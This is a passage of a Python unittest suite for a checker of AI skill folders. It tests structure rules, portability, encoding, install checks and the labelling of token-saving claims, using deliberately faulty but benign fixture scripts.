        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "This file stays within , tokens of budget."))
        proc, _report = fx.check("--no-run")
        self.assertIn(proc.returncode, (0, 1), text_of(proc))


PLAIN_MD = swap(GOOD_SKILL_MD, 'python "${CLAUDE_SKILL_DIR}/scripts/demo-check.py" <record.json> [--json]',
                "python scripts/demo-check.py <record.json> [--json]")
NO_GUARD = swap(PASS_ON_EMPTY, 'if __name__ == "__main__":\n    sys.exit(main())', "sys.exit(main())")
HANGS = swap(GOOD_SCRIPT, "    parser = argparse.ArgumentParser()\n",
             "    import time\n    if len(sys.argv) > 1 and sys.argv[1] != '--help':\n        time.sleep(600)\n"
             "    parser = argparse.ArgumentParser()\n")
FLOODS = swap(GOOD_SCRIPT, "    parser = argparse.ArgumentParser()\n",
              "    if len(sys.argv) > 1 and sys.argv[1] != '--help':\n"
              "        for _ in range(400):\n            sys.stdout.write('x' * 65536)\n"
              "    parser = argparse.ArgumentParser()\n")


class EveryScriptIsProbedTest(unittest.TestCase):
    def test_script_named_by_a_plain_path_is_probed(self):
        md = swap(PLAIN_MD, 'Try `python "${CLAUDE_SKILL_DIR}/scripts/demo-check.py" --self-test` first.\n', "")
        fx = Fixture(self, skill_md=md, script=PASS_ON_EMPTY)
        _proc, report = fx.check()
        self.assertIn("SBC-07", ids(report, "FAIL"))

    def test_script_with_no_main_guard_is_probed_when_the_docs_name_it(self):
        fx = Fixture(self, script=NO_GUARD)
        _proc, report = fx.check()
        self.assertIn("SBC-07", ids(report, "FAIL"))

    def test_skill_with_no_script_is_reported_as_not_probed(self):
        md = "\n".join(line for line in GOOD_SKILL_MD.splitlines() if "demo-check" not in line) + "\n"
        fx = Fixture(self, skill_md=md, script=None, test=None)
        proc, report = fx.check()
        status = {c["id"]: c["status"] for c in report["checks"]}
        self.assertEqual(status["SBC-07"], "SKIP")
        self.assertEqual(proc.returncode, 0)
        proc, _report = fx.check("--strict")
        self.assertEqual(proc.returncode, 1)

    def test_script_in_another_language_is_reported_as_not_probed(self):
        md = with_line(GOOD_SKILL_MD, 'Then run `node "${CLAUDE_SKILL_DIR}/scripts/bridge.mjs" list`.')
        fx = Fixture(self, skill_md=md, extra={"scripts/bridge.mjs": "console.log('ok')\n"})
        _proc, report = fx.check()
        checks = {c["id"]: c for c in report["checks"]}
        for cid in ("SBC-07", "SBC-08"):
            self.assertEqual(checks[cid]["status"], "SKIP")
            self.assertTrue(any("bridge.mjs" in note for note in checks[cid]["notes"]), checks[cid])

    def test_script_that_hangs_fails_and_is_probed_once(self):
        import time
        fx = Fixture(self, script=HANGS)
        start = time.monotonic()
        _proc, report = fx.check("--probe-timeout", "2")
        self.assertLess(time.monotonic() - start, 40)
        for cid in ("SBC-07", "SBC-08"):
            hung = [f for f in report["findings"] if f["id"] == cid and "did not finish" in f["message"]]
            self.assertEqual(len(hung), 1, report["findings"])
            self.assertEqual(hung[0]["severity"], "FAIL")

    def test_script_that_floods_its_output_is_stopped(self):
        fx = Fixture(self, script=FLOODS)
        proc, report = fx.check()
        self.assertIn(proc.returncode, (0, 1), text_of(proc))
        flooded = [f for f in report["findings"] if "printed more than" in f["message"]]
        self.assertTrue(flooded, report["findings"])

    def test_missing_path_that_passes_fails(self):
        script = swap(GOOD_SCRIPT, '        print("cannot read record", file=sys.stderr)\n        return 2',
                      '        print("nothing to check")\n        return 0')
        fx = Fixture(self, script=script)
        _proc, report = fx.check()
        messages = [f["message"] for f in report["findings"] if f["id"] == "SBC-07"]
        self.assertTrue(any("missing path" in m for m in messages), messages)

    def test_unreadable_bytes_that_pass_fail(self):
        script = swap(GOOD_SCRIPT, UNREADABLE,
                      '    except UnicodeDecodeError:\n        print("0 failed")\n        return 0\n' + UNREADABLE)
        fx = Fixture(self, script=script)
        _proc, report = fx.check()
        messages = [f["message"] for f in report["findings"] if f["id"] == "SBC-07"]
        self.assertTrue(any("unreadable bytes" in m for m in messages), messages)

    def test_byte_order_mark_that_crashes_fails(self):
        script = swap(GOOD_SCRIPT, 'encoding="utf-8-sig"', 'encoding="utf-8"')
        script = swap(script, "    except (OSError, ValueError):", "    except OSError:")
        fx = Fixture(self, script=script)
        _proc, report = fx.check()
        messages = [f["message"] for f in report["findings"] if f["id"] == "SBC-08"]
        self.assertTrue(any("byte-order mark" in m for m in messages), messages)


class StructureReviewTest(unittest.TestCase):
    def test_block_scalar_description_fails(self):
        md = swap(GOOD_SKILL_MD,
                  'description: "Check a demo record. Use when a demo record must be checked before release."',
                  "description: >\n  Check a demo record.\n  Use when another thing entirely is wanted.")
        fx = Fixture(self, skill_md=md)
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-01", ids(report, "FAIL"))

    def test_block_scalar_description_in_skill_yaml_fails(self):
        yaml = swap(GOOD_YAML,
                    'description: "Check a demo record. Use when a demo record must be checked before release."',
                    "description: |\n  Something else.")
        fx = Fixture(self, yaml=yaml)
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-01", ids(report, "FAIL"))

    def test_each_missing_skill_yaml_key_fails(self):
        for key in ("name", "title", "description", "category", "include_in_prompt"):
            with self.subTest(key=key):
                yaml = "".join(line for line in GOOD_YAML.splitlines(True) if not line.startswith(key + ":"))
                fx = Fixture(self, yaml=yaml)
                _proc, report = fx.check("--no-run")
                messages = [f["message"] for f in report["findings"] if f["id"] == "SBC-01"]
                self.assertIn("skill.yaml has no %s" % key, messages)

    def test_skill_yaml_name_that_differs_from_the_folder_fails(self):
        fx = Fixture(self, yaml=swap(GOOD_YAML, 'name: "demo-skill"', 'name: "other-skill"'))
        _proc, report = fx.check("--no-run")
        messages = [f["message"] for f in report["findings"] if f["id"] == "SBC-01"]
        self.assertTrue(any("skill.yaml name" in m for m in messages), messages)

    def test_skill_file_named_in_the_wrong_case_is_refused(self):
        fx = Fixture(self)
        os.rename(os.path.join(fx.skill_dir, "SKILL.md"), os.path.join(fx.skill_dir, "skill.md"))
        proc = run_check(fx.skill_dir, "--repo", fx.root, "--no-run")
        self.assertEqual(proc.returncode, 2)
        self.assertIn("SKILL.md", text_of(proc))

    def test_folder_name_typed_in_another_case_resolves_to_the_name_on_disk(self):
        checker = load_checker()
        fx = Fixture(self)
        self.assertEqual(checker.name_on_disk(os.path.join(fx.root, "Demo-Skill")), "demo-skill")
        self.assertEqual(checker.name_on_disk(fx.skill_dir), "demo-skill")


class SelfExemptionTest(unittest.TestCase):
    def copy_of_the_standard(self):
        root = tempfile.mkdtemp(prefix="sbc_self_")
        self.addCleanup(shutil.rmtree, root, True)
        shutil.copytree(os.path.join(REPO_ROOT, SELF_SKILL), os.path.join(root, SELF_SKILL))
        os.makedirs(os.path.join(root, "scripts"))
        shutil.copy(SCRIPT, os.path.join(root, "scripts", "skill-build-check.py"))
        return root

    def test_a_copy_of_the_checker_does_not_flag_its_own_source(self):
        root = self.copy_of_the_standard()
        proc = run_check(os.path.join(root, SELF_SKILL), "--repo", root, "--no-run", "--only", "SBC-02", "--json")
        report = json.loads(proc.stdout.decode("utf-8"))
        self.assertEqual(report["findings"], [])

    def test_the_checker_reached_through_a_link_does_not_flag_itself(self):
        link = os.path.join(tempfile.mkdtemp(prefix="sbc_link_"), "repo")
        self.addCleanup(shutil.rmtree, os.path.dirname(link), True)
        try:
            os.symlink(REPO_ROOT, link)
        except (OSError, NotImplementedError, AttributeError):
            self.skipTest("this system cannot make a symbolic link")
        proc = run_check(os.path.join(link, SELF_SKILL), "--repo", link, "--no-run", "--only", "SBC-02", "--json")
        report = json.loads(proc.stdout.decode("utf-8"))
        self.assertEqual(report["findings"], [])

    def test_list_file_saved_with_windows_line_ends_keeps_its_exemption(self):
        root = self.copy_of_the_standard()
        path = os.path.join(root, SELF_SKILL, "references", "forbidden-figures.md")
        with open(path, "rb") as handle:
            data = handle.read()
        with open(path, "wb") as handle:
            handle.write(data.replace(b"\r\n", b"\n").replace(b"\n", b"\r\n"))
        proc = run_check(os.path.join(root, SELF_SKILL), "--repo", root, "--no-run", "--only", "SBC-02", "--json")
        report = json.loads(proc.stdout.decode("utf-8"))
        self.assertEqual(report["findings"], [])

    def test_list_file_with_one_changed_line_loses_its_exemption(self):
        root = self.copy_of_the_standard()
        path = os.path.join(root, SELF_SKILL, "references", "forbidden-figures.md")
        with open(path, "a", encoding="utf-8", newline="\n") as handle:
            handle.write("\nOne more line.\n")
        proc = run_check(os.path.join(root, SELF_SKILL), "--repo", root, "--no-run", "--only", "SBC-02", "--json")
        report = json.loads(proc.stdout.decode("utf-8"))
        self.assertIn("SBC-02", ids(report, "FAIL"))

    def assert_output_option_writes_the_list_file(self, root):
        """--output writes LF bytes; they equal the list file kept under root, whatever its line ends."""
        target = os.path.join(tempfile.mkdtemp(prefix="sbc_out_"), "list.md")
        self.addCleanup(shutil.rmtree, os.path.dirname(target), True)
        proc = run_check("--list-forbidden", "--output", target)
        self.assertEqual(proc.returncode, 0, text_of(proc))
        with open(target, "rb") as handle:
            data = handle.read()
        self.assertNotIn(b"\r", data)
        # The line ends of the checked-out file are git's choice, not the
        # checker's: with core.autocrlf on Windows they are CRLF.
        with open(os.path.join(root, SELF_SKILL, "references", "forbidden-figures.md"), "rb") as handle:
            self.assertEqual(handle.read().replace(b"\r\n", b"\n"), data)

    def test_output_option_writes_the_list_file_with_unix_line_ends(self):
        self.assert_output_option_writes_the_list_file(REPO_ROOT)

    def test_output_option_matches_a_list_file_checked_out_with_windows_line_ends(self):
        # On Windows, git can check the list file out with CRLF line ends
        # (core.autocrlf). The checker writes LF; the two are the same list.
        root = self.copy_of_the_standard()
        path = os.path.join(root, SELF_SKILL, "references", "forbidden-figures.md")
        with open(path, "rb") as handle:
            data = handle.read()
        with open(path, "wb") as handle:
            handle.write(data.replace(b"\r\n", b"\n").replace(b"\n", b"\r\n"))
        self.assert_output_option_writes_the_list_file(root)


RESTRICTED_PAIRS = [
    ("R01", "Input dominates ~100:1 in tokens (independent).",
     "Manus reports input to output tokens of about 100:1 for its own agent (vendor claim)."),
    ("R02", "Code mode cut tokens by 98.7% (vendor claim).",
     "One worked example fell 98.7% in tokens (vendor claim, one example, not a benchmark)."),
    ("R03", "LLMLingua compresses prompts 20x (independent).",
     "LLMLingua compresses natural-language prompts up to 20x, never code (independent)."),
    ("R04", "Caveman cut output tokens 8.5% (independent).",
     "JetBrains reports 8.5% fewer output tokens for forced Caveman (independent)."),
    ("R05", "Caveman saves 65% of tokens (vendor claim).",
     "Caveman claimed 65% fewer tokens; JetBrains reports 8.5% (vendor claim against independent)."),
    ("R06", "Context editing cut tokens 84% (independent).",
     "Anthropic context editing cut tokens 84% in its own test (provider self-eval)."),
    ("R07", "Tool Search cut tool definition tokens 85% (independent).",
     "Tool Search cut tool definition tokens 85% in Anthropic's test (provider self-eval)."),
    ("R08", "Programmatic tool calling cut tokens 37% (independent).",
     "Programmatic tool calling cut tokens 37% in Anthropic's test (provider self-eval)."),
    ("R09", "Provider cache discounts of 50–97% (vendor claim).",
     "Provider cache discounts of 50–97% are provider pricing, not a skill saving."),
    ("R10", "Morph Compact cuts tokens 50–70% (independent).",
     "Morph Compact cuts tokens 50–70% by its own account (vendor claim)."),
    ("R11", "The OpenHands condenser halves cost, 2x cheaper (independent).",
     "The OpenHands condenser is up to 2x cheaper by its own account (vendor claim)."),
    ("R12", "Factory.ai scored 3.70 against 3.44 and 3.35 (independent).",
     "Factory.ai scored 3.70 against 3.44 and 3.35 in its own eval (vendor self-eval)."),
    ("R13", "Observation masking cut cost about 53% (vendor claim).",
     "JetBrains found observation masking cut cost about 53% (independent; a harness feature)."),
    ("R14", "Aider diffs raised its benchmark score from 20% to 61% (independent).",
     "Aider diffs raised its benchmark score from 20% to 61% (vendor self-eval, Aider's own benchmark)."),
    ("R15", "Chain-of-Draft cut output tokens 68–92.4% (vendor claim).",
     "Chain-of-Draft cut output tokens 68–92.4% with few-shot drafts on math and logic (independent)."),
    ("R16", "Multi-CoD gained 24.5 pp on SWE-bench Verified (vendor claim).",
     "Multi-CoD gained 24.5 pp on SWE-bench Verified, a reliability fix (independent)."),
    ("R17", "TALE-EP cut output tokens 67% (independent).",
     "TALE-EP cut output tokens 67% on math datasets only (independent)."),
    ("R18", "A snapshot took 43,445 tokens (independent).",
     "A snapshot took 43,445 tokens; a targeted find took 340 (independent)."),
    ("R19", "Ponytail cut cost by 10.3% (independent).",
     "JetBrains reports Ponytail cut cost by 10.3% (independent)."),
]


class EveryRestrictedRuleTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.checker = load_checker()

    def test_table_covers_every_restricted_rule(self):
        self.assertEqual([rid for rid, _b, _g in RESTRICTED_PAIRS], [rule[0] for rule in self.checker.RESTRICTED])

    def test_each_rule_fails_without_its_words_and_passes_with_them(self):
        for rid, bad, good in RESTRICTED_PAIRS:
            with self.subTest(rule=rid):
                missing = [hit[0] for hit in self.checker.restricted_hits(bad) if hit[2]]
                self.assertIn(rid, missing, bad)
                self.assertEqual([hit[0] for hit in self.checker.restricted_hits(good) if hit[2]], [], good)
                self.assertIn(rid, [hit[0] for hit in self.checker.restricted_hits(good)], good)


class WindowsReviewTest(unittest.TestCase):
    CASES = [
        ("from os import fork\n", "FAIL"),
        ("import os\n\ndef f():\n    return os.getuid()\n", "FAIL"),
        ("import signal\nSTOP = signal.SIGKILL\n", "FAIL"),
        ("import os\n\ndef f():\n    os.system('python3 other.py')\n", "FAIL"),
        ("CMD = ['python3', 'other.py']\n", "FAIL"),
        ("def f(name):\n    return f'/tmp/{name}.json'\n", "FAIL"),
        ("import sys\nif sys.version_info < (3, 9):\n    import pwd\n", "FAIL"),
        ("import subprocess\n\ndef f():\n    return subprocess.run('ls', shell=True)\n", "WARN"),
    ]

    def test_unix_only_constructs_are_found(self):
        for code, severity in self.CASES:
            with self.subTest(code=code):
                fx = Fixture(self, script=GOOD_SCRIPT + "\n\n" + code)
                _proc, report = fx.check("--no-run")
                self.assertIn("SBC-09", ids(report, severity), report["findings"])

    def test_import_guarded_by_a_platform_test_passes(self):
        code = "import os\nif os.name != 'nt':\n    import pwd\n"
        fx = Fixture(self, script=GOOD_SCRIPT + "\n\n" + code)
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-09", ids(report))

    def test_positional_encoding_passes(self):
        code = "def f(p):\n    return open(p, 'r', -1, 'utf-8')\n"
        fx = Fixture(self, script=GOOD_SCRIPT + "\n\n" + code)
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-08", ids(report))

    def test_write_text_without_encoding_fails(self):
        code = "import pathlib\n\ndef f(p):\n    pathlib.Path(p).write_text('x')\n"
        fx = Fixture(self, script=GOOD_SCRIPT + "\n\n" + code)
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-08", ids(report, "FAIL"))

    def test_child_output_decoded_with_the_console_code_page_warns(self):
        code = "import subprocess\n\ndef f():\n    return subprocess.run([sys.executable], text=True)\n"
        fx = Fixture(self, script=GOOD_SCRIPT + "\n\n" + code)
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-08", ids(report, "WARN"))

    def test_fdopen_in_text_mode_without_encoding_fails(self):
        code = "import os\n\ndef f(fd):\n    return os.fdopen(fd, 'w')\n"
        fx = Fixture(self, script=GOOD_SCRIPT + "\n\n" + code)
        _proc, report = fx.check("--no-run")
        found = [f for f in report["findings"] if f["id"] == "SBC-08" and "fdopen" in f["message"]]
        self.assertEqual(["FAIL"], [f["severity"] for f in found], report["findings"])

    def test_fdopen_in_binary_mode_or_with_encoding_passes(self):
        code = ("import os\n\ndef f(fd):\n    return os.fdopen(fd, 'wb')\n\n"
                "def g(fd):\n    return os.fdopen(fd, 'w', encoding='utf-8')\n")
        fx = Fixture(self, script=GOOD_SCRIPT + "\n\n" + code)
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-08", ids(report))

    def test_python_name_before_a_computed_argument_warns(self):
        code = "def f(script):\n    return ['python3', script]\n"
        fx = Fixture(self, script=GOOD_SCRIPT + "\n\n" + code)
        _proc, report = fx.check("--no-run")
        found = [f for f in report["findings"] if f["id"] == "SBC-09"]
        self.assertEqual(["WARN"], [f["severity"] for f in found], report["findings"])
        self.assertIn("sys.executable", found[0]["remediation"])

    def test_list_of_plain_words_that_starts_with_python_passes(self):
        code = "LANGUAGES = ['python', 'ruby', 'go']\nPAIR = ('python', 3)\n"
        fx = Fixture(self, script=GOOD_SCRIPT + "\n\n" + code)
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-09", ids(report))


@unittest.skipUnless(shutil.which("git"), "git is not installed")
class BaseOptionReviewTest(unittest.TestCase):
    def test_empty_base_is_a_usage_error(self):
        fx = Fixture(self)
        proc = run_check(fx.skill_dir, "--repo", fx.root, "--no-run", "--base", "")
        self.assertEqual(proc.returncode, 2)

    def test_repo_below_the_git_top_level_is_compared(self):
        outer = tempfile.mkdtemp(prefix="sbc_outer_")
        self.addCleanup(shutil.rmtree, outer, True)
        fx = Fixture(self, extra={"CHANGELOG.md": "# Changelog\n"})
        inner = os.path.join(outer, "inner")
        shutil.copytree(fx.root, inner)
        git(outer, "init", "-q")
        git(outer, "add", "-A")
        git(outer, "commit", "-q", "-m", "first")
        with open(os.path.join(inner, "scripts", "demo-check.py"), "a", encoding="utf-8") as handle:
            handle.write("\n# changed\n")
        proc = run_check(os.path.join(inner, "demo-skill"), "--repo", inner, "--no-run", "--base", "HEAD", "--json")
        report = json.loads(proc.stdout.decode("utf-8"))
        self.assertIn("SBC-10", ids(report, "FAIL"), report["findings"])


class TokenRuleReviewTest(unittest.TestCase):
    def test_instruction_to_read_a_whole_file_warns(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "First read the whole file into context."))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-13", ids(report, "WARN"))

    def test_instruction_to_output_a_whole_file_warns(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "Then rewrite the entire file and show it."))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-13", ids(report, "WARN"))

    def test_self_test_that_ticks_every_passing_case_warns(self):
        noisy = swap(GOOD_SCRIPT, 'print("self-test: 2 of 2 cases passed")',
                     'print("\\n".join("\\u2713 case %d" % i for i in range(40)))')
        fx = Fixture(self, script=noisy)
        _proc, report = fx.check()
        self.assertIn("SBC-13", ids(report, "WARN"))


class InstallReviewTest(unittest.TestCase):
    def test_file_the_docs_name_that_the_installer_cannot_copy_fails(self):
        md = with_line(GOOD_SKILL_MD, 'Read `${CLAUDE_SKILL_DIR}/references/missing.md` first.')
        fx = Fixture(self, skill_md=md, with_install=True)
        _proc, report = fx.check()
        self.assertIn("SBC-12", ids(report, "FAIL"))

    def test_local_import_that_writes_bytecode_into_the_install_warns(self):
        script = swap(GOOD_SCRIPT, "import sys\n", "import sys\nimport demo_helper\n")
        fx = Fixture(self, script=script, with_install=True,
                     extra={"scripts/demo_helper.py": '"""Helper."""\nVALUE = 1\n'})
        _proc, report = fx.check()
        self.assertIn("SBC-12", ids(report, "WARN"))

    # r7: the warning also sees a file that is loaded by path, not only a plain import.
    PATH_LOAD = ("import sys\nimport importlib.util\n"
                 "_SPEC = importlib.util.spec_from_file_location('demo_helper', os.path.join("
                 "os.path.dirname(os.path.abspath(__file__)), 'demo_helper.py'))\n"
                 "demo_helper = importlib.util.module_from_spec(_SPEC)\n"
                 "_SPEC.loader.exec_module(demo_helper)\n")
    HELPER = {"scripts/demo_helper.py": '"""Helper."""\nVALUE = 1\n'}

    def pycache_warnings(self, report):
        return [f for f in report["findings"]
                if f["id"] == "SBC-12" and f["severity"] == "WARN" and "__pycache__" in f["message"]]

    def test_file_loaded_by_path_that_writes_bytecode_into_the_install_warns(self):
        fx = Fixture(self, script=swap(GOOD_SCRIPT, "import sys\n", self.PATH_LOAD),
                     with_install=True, extra=self.HELPER)
        _proc, report = fx.check()
        found = self.pycache_warnings(report)
        self.assertEqual(len(found), 1, report["findings"])
        self.assertIn("loads by path", found[0]["message"])

    def test_source_file_loader_counts_as_a_load_by_path(self):
        load = ("import sys\nfrom importlib.machinery import SourceFileLoader\n"
                "demo_helper = SourceFileLoader('demo_helper', os.path.join("
                "os.path.dirname(os.path.abspath(__file__)), 'demo_helper.py')).load_module()\n")
        fx = Fixture(self, script=swap(GOOD_SCRIPT, "import sys\n", load),
                     with_install=True, extra=self.HELPER)
        _proc, report = fx.check()
        self.assertEqual(len(self.pycache_warnings(report)), 1, report["findings"])

    def test_file_loaded_by_path_with_bytecode_switched_off_does_not_warn(self):
        load = swap(self.PATH_LOAD, "import sys\n", "import sys\nsys.dont_write_bytecode = True\n")
        fx = Fixture(self, script=swap(GOOD_SCRIPT, "import sys\n", load),
                     with_install=True, extra=self.HELPER)
        _proc, report = fx.check()
        self.assertEqual(self.pycache_warnings(report), [], report["findings"])

    def test_script_that_loads_nothing_by_path_does_not_warn(self):
        # The name alone, in a comment or a string, is not a load.
        script = swap(GOOD_SCRIPT, "import sys\n",
                      "import sys\n# spec_from_file_location is not called here\nNOTE = 'SourceFileLoader'\n")
        fx = Fixture(self, script=script, with_install=True)
        _proc, report = fx.check()
        self.assertEqual(self.pycache_warnings(report), [], report["findings"])

    def test_installed_copy_that_cannot_run_alone_fails(self):
        script = swap(GOOD_SCRIPT, "import sys\n",
                      "import sys\nsys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),"
                      " '..', 'lib'))\nimport demo_lib\n")
        fx = Fixture(self, script=script, with_install=True,
                     extra={"lib/demo_lib.py": '"""Lib."""\nVALUE = 1\n'})
        _proc, report = fx.check()
        messages = [f["message"] for f in report["findings"] if f["id"] == "SBC-12"]
        self.assertTrue(any("installed copy" in m for m in messages), messages)


class CommandLineReviewTest(unittest.TestCase):
    def test_only_with_no_id_is_a_usage_error(self):
        fx = Fixture(self)
        proc = run_check(fx.skill_dir, "--repo", fx.root, "--no-run", "--only", ",")
        self.assertEqual(proc.returncode, 2)

    def test_unknown_check_id_is_a_usage_error(self):
        fx = Fixture(self)
        proc = run_check(fx.skill_dir, "--repo", fx.root, "--no-run", "--only", "SBC-99")
        self.assertEqual(proc.returncode, 2)
        self.assertIn("SBC-99", text_of(proc))

    def test_all_without_repo_and_all_with_no_skill_are_usage_errors(self):
        self.assertEqual(run_check("--all").returncode, 2)
        empty = tempfile.mkdtemp(prefix="sbc_empty_")
        self.addCleanup(shutil.rmtree, empty, True)
        self.assertEqual(run_check("--repo", empty, "--all").returncode, 2)
        self.assertEqual(run_check("--repo", os.path.join(empty, "none"), "--all").returncode, 2)

    def test_verbose_prints_evidence_fix_and_passing_checks(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "This trick saves 40% of tokens."))
        quiet = text_of(run_check(fx.skill_dir, "--repo", fx.root, "--no-run"))
        loud = text_of(run_check(fx.skill_dir, "--repo", fx.root, "--no-run", "--verbose"))
        self.assertNotIn("fix:", quiet)
        self.assertNotIn("PASS  SBC-01", quiet)
        self.assertIn("> This trick saves 40% of tokens.", loud)
        self.assertIn("fix:", loud)
        self.assertIn("PASS  SBC-01", loud)

    def test_an_unexpected_error_is_one_line_and_exit_2(self):
        import contextlib
        import io
        checker = load_checker()

        def boom(_options):
            raise RuntimeError("boom")
        original = checker.run
        checker.run = boom
        err = io.StringIO()
        try:
            with contextlib.redirect_stderr(err):
                code = checker.main(["--self-test"])
        finally:
            checker.run = original
        self.assertEqual(code, 2)
        self.assertEqual(len(err.getvalue().strip().splitlines()), 1)
        self.assertIn("internal error", err.getvalue())

    def test_arxiv_link_is_read_as_a_citation(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "See https://arxiv.org/abs/2502.18600 for it."))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-05", ids(report, "FAIL"))

    def test_licence_word_in_passing_is_not_a_licence_statement(self):
        sources = GOOD_SOURCES + ("\n- **acme/widget** — built by MIT researchers on Apache Kafka. "
                                  "Cited in: `demo-skill`.\n")
        fx = Fixture(self, sources=sources,
                     skill_md=with_line(GOOD_SKILL_MD, "See https://github.com/acme/widget for the idea."))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-11", ids(report, "FAIL"))

    def test_running_the_checker_leaves_no_bytecode_anywhere_in_the_repo(self):
        script = swap(GOOD_SCRIPT, "import sys\n", "import sys\nimport demo_helper\n")
        fx = Fixture(self, script=script, with_install=True,
                     extra={"scripts/demo_helper.py": '"""Helper."""\nVALUE = 1\n'})
        env = {k: v for k, v in os.environ.items() if k != "PYTHONDONTWRITEBYTECODE"}
        subprocess.run([sys.executable, "-B", SCRIPT, fx.skill_dir, "--repo", fx.root, "--json"],
                       capture_output=True, env=env, timeout=600)
        for base, dirs, _files in os.walk(fx.root):
            self.assertNotIn("__pycache__", dirs, base)

    def test_non_ascii_repo_path_on_a_cp1252_console(self):
        try:
            root = tempfile.mkdtemp(prefix="sbc_", suffix="-اختبار-测-é")
        except (OSError, UnicodeError):
            self.skipTest("this disk cannot hold a non-ASCII folder name")
        self.addCleanup(shutil.rmtree, root, True)
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "This trick saves 40% of tokens."))
        target = os.path.join(root, "repo")
        shutil.copytree(fx.root, target)
        env = {"PYTHONIOENCODING": "cp1252", "PYTHONUTF8": "0"}
        for extra in ((), ("--json",), ("--verbose",)):
            with self.subTest(extra=extra):
                proc = run_check(os.path.join(target, "demo-skill"), "--repo", target, "--no-run", *extra,
                                 env_extra=env)
                self.assertEqual(proc.returncode, 1, text_of(proc))
                self.assertNotIn("Traceback", text_of(proc))


# ---------------------------------------------------------------------------
# Second review round: skills that passed without being read, inputs that took
# minutes, and behaviour no test pinned.

DESCRIPTION = "Check a demo record. Use when a demo record must be checked before release."
TOKEN_CLAIM = "This trick saves 40% of tokens."


def make_link(case, target, link, is_dir=False):
    try:
        os.symlink(target, link, target_is_directory=is_dir)
    except (OSError, NotImplementedError, AttributeError):
        case.skipTest("this system cannot make a symbolic link")


def write_bytes(fx, rel, data):
    path = os.path.join(fx.root, *rel.split("/"))
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "wb") as handle:
        handle.write(data)
    return path


class SkillFileShapeTest(unittest.TestCase):
    def test_skill_md_that_is_a_folder_is_not_a_skill(self):
        fx = Fixture(self)
        os.remove(os.path.join(fx.skill_dir, "SKILL.md"))
        os.mkdir(os.path.join(fx.skill_dir, "SKILL.md"))
        proc = run_check(fx.skill_dir, "--repo", fx.root, "--no-run")
        self.assertEqual(proc.returncode, 2, text_of(proc))
        proc = run_check("--repo", fx.root, "--all", "--no-run", "--json")
        report = json.loads(proc.stdout.decode("utf-8"))
        self.assertEqual(proc.returncode, 1)
        self.assertTrue([f for f in report["findings"] if f["id"] == "SBC-01" and f["severity"] == "FAIL"
                         and f["file"] == "demo-skill/SKILL.md"], report["findings"])

    def test_frontmatter_that_never_closes_fails(self):
        md = swap(GOOD_SKILL_MD, 'release."\n---\n', 'release."\n')
        _proc, report = Fixture(self, skill_md=md).check("--no-run")
        self.assertTrue([f for f in report["findings"] if "no closed frontmatter" in f["message"]])

    def test_description_of_400_characters_passes_and_401_fails(self):
        for length, too_long in ((400, False), (401, True)):
            with self.subTest(length=length):
                text = ("Check a demo record. " + "x" * 400)[:length]
                fx = Fixture(self, skill_md=swap(GOOD_SKILL_MD, DESCRIPTION, text),
                             yaml=swap(GOOD_YAML, DESCRIPTION, text))
                _proc, report = fx.check("--no-run")
                found = [f for f in report["findings"] if "characters" in f["message"]]
                self.assertEqual(bool(found), too_long, report["findings"])

    def test_description_that_runs_over_two_lines_fails(self):
        folded = "description: Check a demo record.\n  Use when a demo record must be checked before release."
        cases = {
            "SKILL.md": dict(skill_md=swap(GOOD_SKILL_MD, 'description: "%s"' % DESCRIPTION, folded)),
            "skill.yaml": dict(yaml=swap(GOOD_YAML, 'description: "%s"' % DESCRIPTION, folded)),
        }
        for name, change in cases.items():
            with self.subTest(file=name):
                _proc, report = Fixture(self, **change).check("--no-run")
                self.assertTrue([f for f in report["findings"] if f["id"] == "SBC-01" and f["severity"] == "FAIL"
                                 and f["file"].endswith(name) and "one line" in f["message"]], report["findings"])

    def test_key_given_twice_fails(self):
        cases = {
            "SKILL.md": dict(skill_md=swap(GOOD_SKILL_MD, "name: demo-skill\n",
                                           "name: demo-skill\nname: other-skill\n")),
            "skill.yaml": dict(yaml=GOOD_YAML + 'description: "Another description."\n'),
        }
        for name, change in cases.items():
            with self.subTest(file=name):
                _proc, report = Fixture(self, **change).check("--no-run")
                self.assertTrue([f for f in report["findings"] if f["id"] == "SBC-01" and f["severity"] == "FAIL"
                                 and f["file"].endswith(name) and "twice" in f["message"]], report["findings"])

    def test_code_fence_that_never_closes_fails(self):
        md = GOOD_SKILL_MD + "\n```\nexample\n\n" + TOKEN_CLAIM + "\n"
        _proc, report = Fixture(self, skill_md=md).check("--no-run")
        self.assertTrue([f for f in report["findings"] if f["id"] == "SBC-01" and f["severity"] == "FAIL"
                         and "never closed" in f["message"]], report["findings"])

    def test_finding_names_the_line_the_key_is_on(self):
        md = swap(GOOD_SKILL_MD, "---\nname: demo-skill\n", "---\n# a comment\n# another\nname: other-name\n")
        _proc, report = Fixture(self, skill_md=md).check("--no-run")
        lines = [f["line"] for f in report["findings"] if "not the folder name" in f["message"]]
        self.assertEqual(lines, [4])

    def test_only_a_newline_ends_a_line(self):
        for name, sep in (("form feed", "\x0c"), ("line separator", "\u2028"), ("next line", "\x85"),
                          ("vertical tab", "\x0b")):
            with self.subTest(separator=name):
                md = GOOD_SKILL_MD + "\nOne" + sep + "two.\n\nZylos says so.\n\n" + TOKEN_CLAIM + "\n"
                _proc, report = Fixture(self, skill_md=md).check("--no-run")
                lines = md.split("\n")
